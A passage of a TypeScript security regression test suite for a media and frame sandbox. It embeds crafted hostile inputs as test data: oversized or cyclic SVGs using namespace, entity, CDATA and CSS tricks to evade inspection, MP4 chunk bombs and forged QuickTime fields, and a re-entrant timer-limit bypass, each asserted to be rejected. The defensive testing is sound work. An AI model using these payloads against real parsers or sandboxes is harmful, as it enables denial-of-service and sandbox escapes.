  // Valid AOT 5 wrapping AAC-LC (coreAot=2): 00101011 00010001 10001000 => 0x2b 0x11 0x88 (srIdx=6 24kHz, chCfg=2, extSrIdx=3 48kHz, coreAot=2)
  const validSbrEst = estimateEncodedAudioSamples(buildEsdsMp4(new Uint8Array([0x2b, 0x11, 0x88]), 2, 16), 32_000_000, 48_000);
  assert.equal(validSbrEst.ok, true, "Valid AOT 5 (SBR) wrapping AAC-LC (coreAot=2) must remain allowed");

  // 2. SVG non-ASCII namespace prefixes, namespaced attribute shadowing, leading-zero numeric entities, and fail-closed units.
  const nonAsciiNsSvg =
    '<é:svg xmlns:é="http://www.w3.org/2000/svg" width="99999" height="99999"><é:foreignObject/><é:g id="a"><é:use href="#a"/></é:g></é:svg>';
  assert.equal(inspectSvgPayload(ascii(nonAsciiNsSvg), "image/svg+xml").ok, false, "non-ASCII XML namespace prefix must not bypass SVG inspection");
  const nonAsciiForeign = '<é:svg xmlns:é="http://www.w3.org/2000/svg"><é:foreignObject/></é:svg>';
  assert.equal(inspectSvgPayload(ascii(nonAsciiForeign), "image/svg+xml").ok, false, "non-ASCII namespaced <foreignObject> must be rejected");
  const shadowedDimSvg =
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://x" x:width="10" x:height="10" width="99999" height="99999"/>';
  assert.equal(inspectSvgPayload(ascii(shadowedDimSvg), "image/svg+xml").ok, false, "namespaced x:width must not shadow real SVG width");
  const shadowedUseSvg =
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://x"><g x:id="fake" id="a"><use x:href="" href="#a"/></g></svg>';
  assert.equal(inspectSvgPayload(ascii(shadowedUseSvg), "image/svg+xml").ok, false, "namespaced x:id/x:href must not shadow cyclic <use>");
  const shadowedBlurSvg =
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://x"><filter x:width="10" width="9999%"><feGaussianBlur x:stdDeviation="1" stdDeviation="9999"/></filter></svg>';
  assert.equal(inspectSvgPayload(ascii(shadowedBlurSvg), "image/svg+xml").ok, false, "namespaced x:stdDeviation must not shadow real stdDeviation");
  const leadingZeroDimSvg =
    '<svg xmlns="http://www.w3.org/2000/svg" width="&#000000000000057;9999" height="&#000000000000057;9999"/>';
  assert.equal(inspectSvgPayload(ascii(leadingZeroDimSvg), "image/svg+xml").ok, false, "leading-zero numeric entity must not bypass SVG width/height");
  const leadingZeroUseSvg =
    '<svg xmlns="http://www.w3.org/2000/svg"><g id="a"><use href="&#000000000000035;a"/></g></svg>';
  assert.equal(inspectSvgPayload(ascii(leadingZeroUseSvg), "image/svg+xml").ok, false, "leading-zero numeric entity must not bypass SVG <use> cycle detection");
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="99999ex" height="99999ex"/>'), "image/svg+xml").ok,
    false,
    "oversized ex unit must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="100vw" height="100vh"/>'), "image/svg+xml").ok,
    false,
    "unsupported vw/vh units must fail closed on <svg>",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="calc(99999px)" height="100"/>'), "image/svg+xml").ok,
    false,
    "calc() width must fail closed on <svg>",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg"><filter width="10000ex" height="10000ex"><feGaussianBlur stdDeviation="2"/></filter></svg>'), "image/svg+xml").ok,
    false,
    "oversized ex unit on <filter> must be rejected",
  );
  assert.equal(
    inspectSvgPayload(ascii('<svg xmlns="http://www.w3.org/2000/svg" width="auto" height="auto" viewBox="0 0 64 64"><rect width="64" height="64"/></svg>'), "image/svg+xml").ok,
    true,
    "valid SVG with width=auto/height=auto and bounded viewBox must remain allowed",
  );

  // 3. REUSED_FRAME_BLOCKED_OBSERVERS blocks idle callbacks & observers in desktop Hydra/Strudel frames without breaking Playwright's MutationObserver, and installScopedTimers/installScopedEventListeners revoke cross-epoch callbacks and block window message interception.
  const { REUSED_FRAME_BLOCKED_OBSERVERS } = await import("../../shared/frame-sandbox.ts");
  for (const name of ["requestIdleCallback", "cancelIdleCallback", "ResizeObserver", "MutationObserver", "IntersectionObserver", "PerformanceObserver", "ReportingObserver"]) {
    assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes(name), `REUSED_FRAME_BLOCKED_OBSERVERS must block ${name}`);
  }
  assert.equal(DEFAULT_BLOCKED_GLOBALS.includes("MutationObserver"), false, "DEFAULT_BLOCKED_GLOBALS must preserve MutationObserver for Playwright InjectedScript");
  assert.match(readFileSync(resolve(process.cwd(), "hydra", "main.ts"), "utf8"), /REUSED_FRAME_BLOCKED_OBSERVERS/);
  assert.match(readFileSync(resolve(process.cwd(), "strudel", "main.ts"), "utf8"), /REUSED_FRAME_BLOCKED_OBSERVERS/);
  const frameSandboxUrl = pathToFileURL(resolve(process.cwd(), "shared/frame-sandbox.ts")).href;
  const scopedScript = `
    import assert from "node:assert/strict";
    import { installScopedTimers, installScopedEventListeners } from ${JSON.stringify(frameSandboxUrl)};
    const fakeWin = new EventTarget();
    Object.defineProperty(fakeWin, "onmessage", { configurable: true, enumerable: true, get() { return null; }, set() {} });
    fakeWin.EventTarget = EventTarget;
    fakeWin.AbortSignal = AbortSignal;
    let hostMessages = 0;
    let sketchEvents = 0;
    const listeners = installScopedEventListeners({ target: fakeWin, label: "TestSandbox", maxListeners: 8 });
    listeners.addHostListener(fakeWin, "message", () => { hostMessages++; });
    // Untrusted code cannot register window "message" or assign window.onmessage.
    assert.throws(() => fakeWin.addEventListener("message", () => {}), /message/);
    assert.throws(() => { fakeWin.onmessage = () => {}; }, /onmessage/);
    // Aborted signals (both pre-aborted and aborted after registration) must release their listener slots.
    for (let i = 0; i < 12; i++) {
      const ac = new AbortController();
      fakeWin.addEventListener("abortable", () => {}, { signal: ac.signal });
      ac.abort();
      const preAborted = new AbortController();
      preAborted.abort();
      fakeWin.addEventListener("abortable", () => {}, { signal: preAborted.signal });
    }
    // Untrusted non-message listeners fire within their epoch and are revoked by resetEpoch().
    fakeWin.addEventListener("custom", () => { sketchEvents++; });
    fakeWin.dispatchEvent(new Event("custom"));
    assert.equal(sketchEvents, 1);
    listeners.resetEpoch();
    fakeWin.dispatchEvent(new Event("custom"));
    assert.equal(sketchEvents, 1, "resetEpoch must detach previous epoch's listeners");
    fakeWin.dispatchEvent(new Event("message"));
    assert.equal(hostMessages, 1, "host listener registered via addHostListener must survive resetEpoch");
    // Scoped timers cancel cleanly on resetEpoch().
    let timerFired = 0;
    const timerTarget = { setTimeout, clearTimeout, setInterval, clearInterval };
    const timers = installScopedTimers({ target: timerTarget, label: "TestSandbox", maxTimers: 8 });
    timerTarget.setTimeout(() => { timerFired++; }, 20);
    timers.resetEpoch();
    await new Promise((r) => setTimeout(r, 50));
    assert.equal(timerFired, 0, "resetEpoch must cancel prior epoch's timers");
    console.log("SCOPED_FRAME_PASS42_OK");
  `;
  const scopedRun = spawnSync(process.execPath, ["--input-type=module", "-e", scopedScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(scopedRun.status, 0, `Pass 42 scoped timers/listeners test failed:\n${scopedRun.stderr}`);
  assert.match(scopedRun.stdout, /SCOPED_FRAME_PASS42_OK/);
});

test("Pass 43: bare addEventListener/body.onmessage/aux-timers/re-entrant delay, MP4 PCM stsc/qtVer2, SVG CDATA/font-size/CSS-style, and symmetric Ditto origins", async () => {
  const { readFileSync } = await import("node:fs");
  const { resolve } = await import("node:path");
  const { spawnSync } = await import("node:child_process");
  const { pathToFileURL } = await import("node:url");
  const ascii = (s: string) => new TextEncoder().encode(s);

  // 1. Frame sandbox: bare addEventListener("message", fn), HTMLBodyElement/HTMLFrameSetElement.prototype.onmessage,
  //    scheduler/Animation/AbortSignal.timeout/Element.animate lockdown, DOM pruning, and re-entrant delay.valueOf() maxTimers guard.
  const { REUSED_FRAME_BLOCKED_OBSERVERS } = await import("../../shared/frame-sandbox.ts");
  for (const name of ["scheduler", "TaskController", "TaskSignal", "Animation", "DocumentTimeline"]) {
    assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes(name), `REUSED_FRAME_BLOCKED_OBSERVERS must block ${name}`);
  }
  const frameSandboxUrl = pathToFileURL(resolve(process.cwd(), "shared/frame-sandbox.ts")).href;
  const pass43FrameScript = `
    import assert from "node:assert/strict";
    import { installScopedTimers, installScopedEventListeners } from ${JSON.stringify(frameSandboxUrl)};

    // Fake DOM / WindowEventHandlers environment in Node
    const fakeWin = new EventTarget();
    class FakeHTMLBodyElement {}
    Object.defineProperty(FakeHTMLBodyElement.prototype, "onmessage", { configurable: true, enumerable: true, get() { return null; }, set() {} });
    Object.defineProperty(FakeHTMLBodyElement.prototype, "onmessageerror", { configurable: true, enumerable: true, get() { return null; }, set() {} });
    class FakeHTMLFrameSetElement {}
    Object.defineProperty(FakeHTMLFrameSetElement.prototype, "onmessage", { configurable: true, enumerable: true, get() { return null; }, set() {} });
    Object.defineProperty(FakeHTMLFrameSetElement.prototype, "onmessageerror", { configurable: true, enumerable: true, get() { return null; }, set() {} });
    class FakeElement { animate() { return { onfinish: null }; } }
    class FakeDocument { getAnimations() { return []; } }
    class FakeNode {
      constructor(name) { this.name = name; this._children = []; }
      get firstChild() { return this._children[0] ?? null; }
      get nextSibling() {
        if (!this._parent) return null;
        const i = this._parent._children.indexOf(this);
        return i >= 0 && i + 1 < this._parent._children.length ? this._parent._children[i + 1] : null;
      }
      appendChild(c) { c._parent = this; this._children.push(c); return c; }
      removeChild(c) {
        const i = this._children.indexOf(c);
        if (i >= 0) { this._children.splice(i, 1); c._parent = null; }
        return c;
      }
    }
    const head = new FakeNode("head");
    const body = new FakeNode("body");
    const baseStyle = new FakeNode("style");
    head.appendChild(baseStyle);
    const fakeDoc = new FakeDocument();
    fakeDoc.head = head;
    fakeDoc.body = body;
    fakeDoc.documentElement = { onmousemove: null, onpointerover: null };
    Object.defineProperty(fakeWin, "onmessage", { configurable: true, enumerable: true, get() { return null; }, set() {} });
    Object.defineProperty(fakeWin, "onpointerover", { configurable: true, enumerable: true, writable: true, value: null });
    fakeWin.EventTarget = EventTarget;
    class FakeAbortSignal { static timeout() { return {}; } }
    fakeWin.AbortSignal = FakeAbortSignal;
    fakeWin.HTMLBodyElement = FakeHTMLBodyElement;
    fakeWin.HTMLFrameSetElement = FakeHTMLFrameSetElement;
    fakeWin.Element = FakeElement;
    fakeWin.Document = FakeDocument;
    fakeWin.Node = FakeNode;
    fakeWin.document = fakeDoc;

    const listeners = installScopedEventListeners({
      target: fakeWin,
      label: "TestSandbox",
      maxListeners: 8,
      pruneAddedDomNodes: true,
    });

    // Bare addEventListener("message", fn) with this === undefined or null must be blocked!
    const bareAdd = EventTarget.prototype.addEventListener;
    assert.throws(() => bareAdd.call(undefined, "message", () => {}), /message/);
    assert.throws(() => bareAdd.call(null, "message", () => {}), /message/);
    assert.throws(() => bareAdd.call(undefined, "messageerror", () => {}), /messageerror/);
    // Bare addEventListener("custom", fn) must be tracked on fakeWin and revoked by resetEpoch().
    let bareHits = 0;
    bareAdd.call(undefined, "custom", () => { bareHits++; });
    fakeWin.dispatchEvent(new Event("custom"));
    assert.equal(bareHits, 1);
    listeners.resetEpoch();
    fakeWin.dispatchEvent(new Event("custom"));
    assert.equal(bareHits, 1, "bare addEventListener must be tracked and revoked on resetEpoch");

    // HTMLBodyElement.prototype and HTMLFrameSetElement.prototype onmessage/onmessageerror must throw.
    const bodyInst = new FakeHTMLBodyElement();
    const fsInst = new FakeHTMLFrameSetElement();
    assert.throws(() => { bodyInst.onmessage = () => {}; }, /onmessage/);
    assert.throws(() => { bodyInst.onmessageerror = () => {}; }, /onmessageerror/);
    assert.throws(() => { fsInst.onmessage = () => {}; }, /onmessage/);
    assert.throws(() => { fsInst.onmessageerror = () => {}; }, /onmessageerror/);

    // AbortSignal.timeout and Element.prototype.animate must be disabled.
    assert.throws(() => fakeWin.AbortSignal.timeout(10), /AbortSignal\.timeout/);
    assert.throws(() => new FakeElement().animate([], { duration: 10 }), /Element\.prototype\.animate/);

    // Extended on* handlers (e.g. onpointerover) and untrusted DOM additions must be cleared/pruned on resetEpoch().
    fakeWin.onpointerover = () => {};
    fakeDoc.documentElement.onpointerover = () => {};
    const evilDiv = new FakeNode("div");
    body.appendChild(evilDiv);
    const evilStyle = new FakeNode("style");
    head.appendChild(evilStyle);
    listeners.resetEpoch();
    assert.equal(fakeWin.onpointerover, null);
    assert.equal(fakeDoc.documentElement.onpointerover, null);
    assert.equal(body._children.length, 0, "untrusted body additions must be pruned on resetEpoch");
    assert.deepEqual(head._children, [baseStyle], "initial head baseline must survive while untrusted style is pruned");

    // Re-entrant delay.valueOf() must NOT bypass installScopedTimers maxTimers.
    let scheduled = 0;
    const rawSetTimeout = (cb, ms) => { scheduled++; return setTimeout(cb, ms); };
    const timerTarget = { setTimeout: rawSetTimeout, clearTimeout, setInterval, clearInterval };
    const timers = installScopedTimers({ target: timerTarget, label: "TestSandbox", maxTimers: 4 });
    let depth = 0;
    const evilDelay = {
      valueOf() {
        if (++depth < 20) {
          try { timerTarget.setTimeout(() => {}, evilDelay); } catch {}
        }
        return 60000;
      },
    };
    assert.throws(() => timerTarget.setTimeout(() => {}, evilDelay), /limit exceeded/);
    assert.ok(scheduled <= 4, "re-entrant delay.valueOf() must never schedule more than maxTimers=" + 4 + " (got " + scheduled + ")");
    timers.resetEpoch();

    // Ditto Review regression: activating pruneAddedDomNodes while document.body is null must NOT prune
    // body content added afterward, while still pruning captured containers (document.head), and
    // allowUntrustedRegistration must reject listeners while a stopped evaluation is settling.
    class LateET {
      constructor() { this._ls = []; }
      addEventListener(type, fn) { this._ls.push([type, fn]); }
      removeEventListener(type, fn) { this._ls = this._ls.filter(([t, f]) => t !== type || f !== fn); }
      dispatch(type) { for (const [t, f] of [...this._ls]) if (t === type) f({ type }); }
    }
    const lateWin = new LateET();
    let lateOnClick = null;
    Object.defineProperty(lateWin, "onclick", {
      configurable: true,
      enumerable: true,
      get() { return lateOnClick; },
      set(v) { lateOnClick = v; },
    });
    const lateAudioNode = new LateET();
    const lateHead = new FakeNode("head");
    const lateBase = new FakeNode("meta");
    lateHead.appendChild(lateBase);
    const lateDoc = new FakeDocument();
    lateDoc.head = lateHead;
    lateDoc.body = null;
    lateDoc.documentElement = {};
    lateWin.EventTarget = LateET;
    lateWin.Document = FakeDocument;
    lateWin.Node = FakeNode;
    lateWin.document = lateDoc;
    let allowReg = true;
    const lateListeners = installScopedEventListeners({
      target: lateWin,
      label: "LateSandbox",
      maxListeners: 8,
      pruneAddedDomNodes: true,
      allowUntrustedRegistration: () => allowReg,
      allowAudioNodeEnded: (r) => r === lateAudioNode,
    });
    // Now document.body arrives later with trusted content; head also gets an untrusted child.
    const lateBody = new FakeNode("body");
    const trustedChild = new FakeNode("canvas");
    lateBody.appendChild(trustedChild);
    lateDoc.body = lateBody;
    lateHead.appendChild(new FakeNode("style"));
    lateListeners.resetEpoch();
    assert.deepEqual(lateBody._children, [trustedChild], "uncaptured body container must never be pruned on resetEpoch");
    assert.deepEqual(lateHead._children, [lateBase], "captured head container must still prune untrusted additions");
    // While settling (allowReg === false), regular listeners and inline on* assignments must be rejected,
    // while host AudioNode "ended" cleanup listeners remain allowed but are epoch-gated across resetEpoch().
    allowReg = false;
    assert.throws(() => lateWin.addEventListener("custom", () => {}), /settling/);
    let endedHits = 0;
    lateAudioNode.addEventListener("ended", () => { endedHits++; });
    lateAudioNode.dispatch("ended");
    assert.equal(endedHits, 1, "host AudioNode ended listener must still work during settlement");
    lateListeners.resetEpoch();
    lateAudioNode.dispatch("ended");
    assert.equal(endedHits, 1, "epoch-gated host AudioNode ended listener must not fire after resetEpoch");
    assert.throws(() => { lateWin.onclick = () => {}; }, /settling/);
    assert.equal(lateWin.onclick, null, "rejected inline handler assignment must leave handler null");
    // Clearing to null must still succeed while settling.
    lateWin.onclick = null;
    console.log("PASS43_FRAME_OK");
  `;
  const frameRun = spawnSync(process.execPath, ["--input-type=module", "-e", pass43FrameScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(frameRun.status, 0, `Pass 43 frame-sandbox test failed:\n${frameRun.stderr}`);
  assert.match(frameRun.stdout, /PASS43_FRAME_OK/);

  // 2. MP4/MOV PCM stsc.samples_per_chunk * stco OOM bypass + qtVer=2 forged qtBitsPerChannel dilution.
  const u32 = (n: number) => Buffer.from([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const u16 = (n: number) => Buffer.from([(n >>> 8) & 0xff, n & 0xff]);
  const box = (type: string, body: Buffer) => Buffer.concat([u32(8 + body.length), Buffer.from(type, "ascii"), body]);
  const fullBox = (type: string, ver: number, flags: number, body: Buffer) =>
    box(type, Buffer.concat([Buffer.from([ver, (flags >>> 16) & 0xff, (flags >>> 8) & 0xff, flags & 0xff]), body]));
  const buildPcmMp4 = (opts: {
    fourcc: string;
    qtVer?: number;
    channels?: number;
    sampleRate?: number;
    qtBitsPerChannel?: number;
    stszFixedSize: number;
    stszCount: number;
    stscSamplesPerChunk: number;
    chunkCount: number;
  }) => {
    const ch = opts.channels ?? 2;
    const sr = opts.sampleRate ?? 1000;
    const qtVer = opts.qtVer ?? 0;
    const ftyp = box("ftyp", Buffer.from("qt  \x00\x00\x02\x00qt  ", "latin1"));
    const mvhd = fullBox("mvhd", 0, 0, Buffer.concat([u32(0), u32(0), u32(sr), u32(1), Buffer.alloc(80)]));
    const mdhd = fullBox("mdhd", 0, 0, Buffer.concat([u32(0), u32(0), u32(sr), u32(1), u32(0)]));
    const hdlr = fullBox("hdlr", 0, 0, Buffer.concat([u32(0), Buffer.from("soun", "ascii"), Buffer.alloc(12)]));
    let entryBody: Buffer;
    if (qtVer === 2) {
      const f64 = Buffer.alloc(8);
      f64.writeDoubleBE(sr, 0);
      entryBody = Buffer.concat([
        Buffer.alloc(6),
        u16(1), // data ref idx
        u16(2), // qtVer=2
        u16(0),
        u32(0),
        u16(3),
        u16(16),
        u16(0xfffe),
        u16(0),
        u32(0x00010000),
        u32(72), // sizeOfStructOnly
        f64, // float64 sampleRate
        u32(ch), // numAudioChannels
        u32(0x7f000000),
        u32(opts.qtBitsPerChannel ?? 8), // constBitsPerChannel
        u32(0), // formatSpecificFlags
        u32(0), // constBytesPerAudioPacket
        u32(1), // constLPCMFramesPerAudioPacket
      ]);
    } else {
      entryBody = Buffer.concat([
        Buffer.alloc(6),
        u16(1), // data ref idx
        u16(0), // qtVer=0
        u16(0),
        u32(0),
        u16(ch),
        u16(8),
        u16(0),
        u16(0),
        u32((sr << 16) >>> 0),
      ]);
    }
    const stsd = fullBox("stsd", 0, 0, Buffer.concat([u32(1), box(opts.fourcc, entryBody)]));
    const stts = fullBox("stts", 0, 0, Buffer.concat([u32(1), u32(1), u32(1)]));
    const stsc = fullBox("stsc", 0, 0, Buffer.concat([u32(1), u32(1), u32(opts.stscSamplesPerChunk), u32(1)]));
    const stsz = fullBox("stsz", 0, 0, Buffer.concat([u32(opts.stszFixedSize), u32(opts.stszCount)]));
    const stcoOffsets = Buffer.alloc(opts.chunkCount * 4);
    for (let i = 0; i < opts.chunkCount; i++) stcoOffsets.writeUInt32BE(0, i * 4);
    const stco = fullBox("stco", 0, 0, Buffer.concat([u32(opts.chunkCount), stcoOffsets]));
    const stbl = box("stbl", Buffer.concat([stsd, stts, stsc, stsz, stco]));
    const minf = box("minf", stbl);
    const mdia = box("mdia", Buffer.concat([mdhd, hdlr, minf]));
    const trak = box("trak", mdia);
    const moov = box("moov", Buffer.concat([mvhd, trak]));
    return new Uint8Array(Buffer.concat([ftyp, moov, box("mdat", Buffer.alloc(64))]));
  };
  const pcmChunkBomb = buildPcmMp4({
    fourcc: "raw ",
    channels: 2,
    sampleRate: 1000,
    stszFixedSize: 1,
    stszCount: 1,
    stscSamplesPerChunk: 500_000,
    chunkCount: 1,
  });
  assert.equal(
    estimateEncodedAudioSamples(pcmChunkBomb, 32_000_000, 48000).ok,
    false,
    "MP4 PCM track with oversized stsc.samples_per_chunk * stco must be rejected even when stsz/stts=1",
  );
  const pcmAliasedChunks = buildPcmMp4({
    fourcc: "raw ",
    channels: 2,
    sampleRate: 1000,
    stszFixedSize: 1,
    stszCount: 1,
    stscSamplesPerChunk: 1000,
    chunkCount: 500,
  });
  assert.equal(
    estimateEncodedAudioSamples(pcmAliasedChunks, 32_000_000, 48000).ok,
    false,
    "MP4 PCM track with 500 aliased stco chunks * 1000 spc at 1kHz stereo must exceed 32M budget",
  );
  const qt2DilutedRaw = buildPcmMp4({
    fourcc: "raw ",
    qtVer: 2,
    channels: 2,
    sampleRate: 1000,
    qtBitsPerChannel: 0x7fffffff,
    stszFixedSize: 2,
    stszCount: 500_000,
    stscSamplesPerChunk: 1,
    chunkCount: 1,
  });
  assert.equal(
    estimateEncodedAudioSamples(qt2DilutedRaw, 32_000_000, 48000).ok,
    false,
    "QuickTime v2 forged qtBitsPerChannel on fixed-width raw PCM must not dilute stszBytes",
  );
  const qt2BadLpcm = buildPcmMp4({
    fourcc: "lpcm",
    qtVer: 2,
    channels: 2,
    sampleRate: 48000,
    qtBitsPerChannel: 1024,
    stszFixedSize: 4,
    stszCount: 100,
    stscSamplesPerChunk: 100,
    chunkCount: 1,
  });
  assert.equal(
    estimateEncodedAudioSamples(qt2BadLpcm, 32_000_000, 48000).ok,
    false,
    "QuickTime v2 lpcm with qtBitsPerChannel > 64 must fail closed",
  );
  const validSmallPcm = buildPcmMp4({
    fourcc: "raw ",
    channels: 2,
    sampleRate: 48000,
    stszFixedSize: 2,
    stszCount: 4096,
    stscSamplesPerChunk: 4096,
    chunkCount: 1,
  });
  assert.equal(
    estimateEncodedAudioSamples(validSmallPcm, 32_000_000, 48000).ok,
    true,
    "valid small PCM MP4 with consistent stsc/stco must remain allowed",
  );

  // 3. SVG CDATA unwrap bypass + font-relative unit & CSS style/<style> dimension overrides.
  const cdataHiddenBomb = [
    '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">',
    '<desc><![CDATA[<x a="]]></desc>',
    "<foreignObject width='100' height='100'/>",
    "<svg width='65536' height='65536'/>",
    '<desc><![CDATA[">]]></desc>',
    "</svg>",
  ].join("");
  assert.equal(
    inspectSvgPayload(ascii(cdataHiddenBomb), "image/svg+xml").ok,
    false,
    "CDATA containing quote markup must not hide <foreignObject> or oversized <svg> from structural inspection",
  );
  const fontSizeEmSvg = '<svg xmlns="http://www.w3.org/2000/svg" font-size="65536" width="1em" height="1em"><rect width="100%" height="100%"/></svg>';
  assert.equal(inspectSvgPayload(ascii(fontSizeEmSvg), "image/svg+xml").ok, false, "font-relative em units on <svg> must be rejected");
  const rootFontRemSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="1rem" height="1rem"><style>:root{font-size:65536px}</style></svg>';
  assert.equal(inspectSvgPayload(ascii(rootFontRemSvg), "image/svg+xml").ok, false, "font-relative rem + <style> font-size must be rejected");
  const inlineStyleSizeSvg = '<svg xmlns="http://www.w3.org/2000/svg" style="width:65536px;height:65536px"><rect width="10" height="10"/></svg>';
  assert.equal(inspectSvgPayload(ascii(inlineStyleSizeSvg), "image/svg+xml").ok, false, "inline style width/height override on <svg> must be rejected");
  const cssEscapeStyleSvg = '<svg xmlns="http://www.w3.org/2000/svg" style="w\\69 dth:65536px"><rect width="10" height="10"/></svg>';
  assert.equal(inspectSvgPayload(ascii(cssEscapeStyleSvg), "image/svg+xml").ok, false, "CSS backslash escape in SVG style attribute must be rejected");
  const styleBlockSizeSvg = '<svg xmlns="http://www.w3.org/2000/svg"><style>svg{width:65536px;height:65536px}</style></svg>';
  assert.equal(inspectSvgPayload(ascii(styleBlockSizeSvg), "image/svg+xml").ok, false, "<style> width/height override in SVG must be rejected");
  const styleBlockCdataSizeSvg = '<svg xmlns="http://www.w3.org/2000/svg"><style><![CDATA[svg{height:65536px}]]></style></svg>';
  assert.equal(inspectSvgPayload(ascii(styleBlockCdataSizeSvg), "image/svg+xml").ok, false, "<style> CDATA height override in SVG must be rejected");
  const internalDtdSvg = '<!DOCTYPE svg [<!ELEMENT svg ANY>]><svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"/>';
  assert.equal(inspectSvgPayload(ascii(internalDtdSvg), "image/svg+xml").ok, false, "SVG internal DTD subset must be rejected");
  const cleanStyledSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64" style="background:transparent"><style><![CDATA[rect{fill:#fff}]]></style><rect width="64" height="64"/></svg>';
  assert.equal(inspectSvgPayload(ascii(cleanStyledSvg), "image/svg+xml").ok, true, "clean SVG with non-sizing style and <style> CDATA must remain allowed");

  // 4. Symmetric Ditto origin binding in shared/http.ts + electron/ditto.ts across mintKey(), createEndpoint(), and useEndpoint().
  const dittoSrc = readFileSync(resolve(process.cwd(), "electron", "ditto.ts"), "utf8");
  const sharedHttpSrc43 = readFileSync(resolve(process.cwd(), "shared", "http.ts"), "utf8");
  assert.match(sharedHttpSrc43, /apiOrigin === DEFAULT_DITTO_API_ORIGIN/);
  assert.match(sharedHttpSrc43, /routerOrigin === DEFAULT_DITTO_ROUTER_ORIGIN/);
  const createFn = dittoSrc.slice(dittoSrc.indexOf("export async function createEndpoint"), dittoSrc.indexOf("export async function useEndpoint"));
  assert.ok(
    createFn.indexOf("assertMatchingDittoOrigins(") > 0 &&
      createFn.indexOf("assertMatchingDittoOrigins(") < createFn.indexOf("fetchEndpointRecords()"),
    "createEndpoint() must validate symmetric Ditto origins before contacting management API or creating endpoints",
  );
  const useFn = dittoSrc.slice(dittoSrc.indexOf("export async function useEndpoint"));
  assert.ok(
    useFn.indexOf("assertMatchingDittoOrigins(") > 0 &&
      useFn.indexOf("assertMatchingDittoOrigins(") < useFn.indexOf("fetchEndpointRecords()"),
    "useEndpoint() must validate symmetric Ditto origins before contacting management API",
  );
});

test("Pass 44: MP4 vide-track audio esds, SVG aspect/SMIL/%/CSS & live createElementNS, WebGL2 drawingBufferStorage resize, OfflineAudioContext cap, and reused-frame epoch isolation", async () => {
  const { readFileSync } = await import("node:fs");
  const { resolve } = await import("node:path");
  const { pathToFileURL } = await import("node:url");
  const { spawnSync } = await import("node:child_process");
  const { estimateEncodedAudioSamples } = await import("../../shared/audio-budget.ts");
  const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
  const { isBlockedSandboxSvgTag, REUSED_FRAME_BLOCKED_OBSERVERS } = await import("../../shared/frame-sandbox.ts");

  const ascii = (s: string) => new TextEncoder().encode(s);
  const u32 = (n: number) => new Uint8Array([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const concat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((acc, p) => acc + p.length, 0));
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const box = (type: string, body: Uint8Array) => concat(u32(8 + body.length), ascii(type), body);

  // 1. MP4 hdlr="vide" track smuggling audio esds (OTI=0x6b MP3) in VisualSampleEntry (+86) must fail closed,
  // while legitimate hdlr="vide" (mp4v OTI=0x20) + hdlr="soun" (sowt) passes.
  const buildEsdsBox = (oti: number) => {
    const decCfg = new Uint8Array([0x04, 13, oti, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    const esDescr = concat(new Uint8Array([0x03, 3 + decCfg.length, 0, 1, 0]), decCfg);
    return box("esds", concat(new Uint8Array(4), esDescr));
  };
  const buildVideTrak = (fourcc: string, childBox: Uint8Array) => {
    const visualHeader = new Uint8Array(78); // 86 total with 8B box hdr
    const sampleEntry = box(fourcc, concat(visualHeader, childBox));
    const stsd = box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), sampleEntry));
    const hdlr = box("hdlr", concat(new Uint8Array(8), ascii("vide"), new Uint8Array(12)));
    const stbl = box("stbl", stsd);
    const minf = box("minf", stbl);
    const mdia = box("mdia", concat(hdlr, minf));
    return box("trak", mdia);
  };
  const buildSmallSounTrak = () => {
    const soundBody = new Uint8Array(28);
    soundBody[16] = 0; soundBody[17] = 2; // 2 channels
    soundBody[24] = 0xbb; soundBody[25] = 0x80; // 48000 Hz
    const sampleEntry = box("sowt", soundBody);
    const stsd = box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), sampleEntry));
    const stts = box("stts", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), u32(16), u32(1)));
    const stsz = box("stsz", concat(new Uint8Array([0, 0, 0, 0]), u32(4), u32(16)));
    const hdlr = box("hdlr", concat(new Uint8Array(8), ascii("soun"), new Uint8Array(12)));
    const mdhd = box("mdhd", concat(new Uint8Array(12), u32(48000), u32(16), new Uint8Array(4)));
    return box("trak", box("mdia", concat(mdhd, hdlr, box("minf", box("stbl", concat(stsd, stts, stsz))))));
  };
  const ftyp = box("ftyp", concat(ascii("isom"), u32(0), ascii("isom")));
  const attackMp4 = concat(ftyp, box("moov", concat(buildVideTrak("mp4v", buildEsdsBox(0x6b)), buildSmallSounTrak())));
  assert.equal(
    estimateEncodedAudioSamples(attackMp4, 1_000_000).ok,
    false,
    "MP4 hdlr='vide' track containing audio OTI esds at VisualSampleEntry +86 must fail closed",
  );
  const legitVideoAudioMp4 = concat(ftyp, box("moov", concat(buildVideTrak("mp4v", buildEsdsBox(0x20)), buildSmallSounTrak())));
  const legitRes = estimateEncodedAudioSamples(legitVideoAudioMp4, 1_000_000);
  assert.equal(legitRes.ok, true, "legitimate video (mp4v OTI=0x20) + audio (soun) MP4 must remain allowed");

